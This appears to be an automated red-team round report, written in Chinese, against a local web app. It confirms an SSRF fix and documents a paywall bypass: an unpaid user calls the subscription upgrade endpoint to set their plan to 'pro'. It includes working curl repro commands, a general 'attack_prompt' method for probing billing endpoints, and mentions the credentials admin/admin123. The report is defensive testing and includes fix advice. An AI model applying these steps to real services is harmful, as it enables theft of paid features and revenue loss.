# Round 26 Attack Report

- target: http://localhost:3000
- summary: webhook SSRF（VULN-042）已修好（改走 safeFetch，内网被拦）。新增的订阅/计费里，pro-only 分析端点**本身的套餐校验是对的**（free 访问 → 402），但**升级端点 `POST /api/subscription/upgrade` 不做任何支付校验**——任意 free 用户直接把自己 `plan` 改成 `pro` 即免费解锁 pro 功能（付费墙形同虚设）；且 `plan` 取值无白名单，可设成任意字符串（`enterprise` 等）。这是典型的业务逻辑/付费墙绕过。
- findings_count: 1

## Regression（Round 25→26）

| VULN | 点 | 结论 | 证据 |
|------|----|------|------|
| VULN-042 webhook SSRF | POST /api/webhooks/:id/test | ✅ fixed | 注册 `http://127.0.0.1:3000/api/health` 后 test → `delivery failed`（已走 safeFetch） |

## Findings

### [VULN-043] 订阅升级无支付校验 + 套餐值无白名单 → 免费自助升级 pro，绕过付费墙
- severity: high
- endpoint: POST /api/subscription/upgrade
- repro:
  ```bash
  # free 用户访问 pro 功能被拦（付费墙本身有效）
  curl -s -o /dev/null -w "%{http_code}\n" http://localhost:3000/api/analytics -H "Authorization: Bearer $FREE"   # 402 pro plan required
  # 但升级不需要任何支付，直接把自己变 pro
  curl -s -X POST http://localhost:3000/api/subscription/upgrade -H 'Content-Type: application/json' -H "Authorization: Bearer $FREE" -d '{"plan":"pro"}'   # {"plan":"pro"}
  # 现在 pro 功能解锁
  curl -s -o /dev/null -w "%{http_code}\n" http://localhost:3000/api/analytics -H "Authorization: Bearer $FREE"   # 200
  # 套餐值无白名单，可设任意字符串
  curl -s -X POST http://localhost:3000/api/subscription/upgrade -H 'Content-Type: application/json' -H "Authorization: Bearer $FREE" -d '{"plan":"enterprise"}'   # {"plan":"enterprise"}
  ```
- evidence:
  - free 用户 `GET /api/analytics` → 402 `{"error":"pro plan required"}`（付费墙校验本身有效）。
  - `POST /api/subscription/upgrade {plan:"pro"}` → 200 `{"plan":"pro"}`，**无任何支付/账单/第三方支付确认**，随后 `GET /api/analytics` → 200（解锁成功）。第二个全新用户 freeloader 复现一致。
  - `{plan:"enterprise"}` → 被接受为 `enterprise`（**无取值白名单**；注意 analytics 恰好校验 `plan==="pro"`，故设成非 pro 反而不解锁——但这说明服务端盲信客户端 plan 值）。
- impact: 付费墙可被任意用户零成本绕过——自助把套餐置为 pro 即免费获得全部 pro 权益（此处为 analytics，真实产品中可能是配额、导出、团队席位等）。直接造成收入损失/权益失控；plan 值无白名单也意味着服务端完全信任客户端提交的套餐等级。
- attack_prompt: 对「升级/购买/兑换/改套餐/加额度」类端点，核心问一句：**服务端是否验证了"钱真的收到了"**——即该状态变更是否绑定一个**可信的支付事件**（支付网关回调 / 已验证的收据 / webhook 签名），还是仅凭一个客户端请求就把 `plan`/`credits`/`entitlement` 改了。测法：用未付费账号直接调用升级端点设最高档，再访问付费功能确认是否解锁；顺带提交任意/越级 `plan` 值测有无白名单，以及 `credits`/`seats`/`expiry` 等能否 mass-assign。判据：无支付事件即可变更计费状态、或客户端可控套餐等级即命中。这类「相信客户端说自己付过钱」的逻辑漏洞与技术性 authz 漏洞同样常见且高价值。
- status: open

## Notes for Builder
- 正例：webhook 走 safeFetch 修好（VULN-042）；analytics 的套餐门禁本身有效（free → 402）。
- 问题：`POST /api/subscription/upgrade` 直接根据请求体设置 `plan`，无支付校验、无套餐白名单。建议：套餐变更必须由**已验证的支付事件**驱动（支付网关成功回调/带签名的账单 webhook），不能凭客户端请求直接改；`plan` 只接受白名单值；`credits/seats/expiry` 等计费字段一律服务端计算，禁止客户端 mass-assign。
- 说明：本轮仅把测试账号自升级并访问 analytics，未触碰他人数据；`admin/admin123` 未动。全程未读 app/ 源码、package.json、.git。
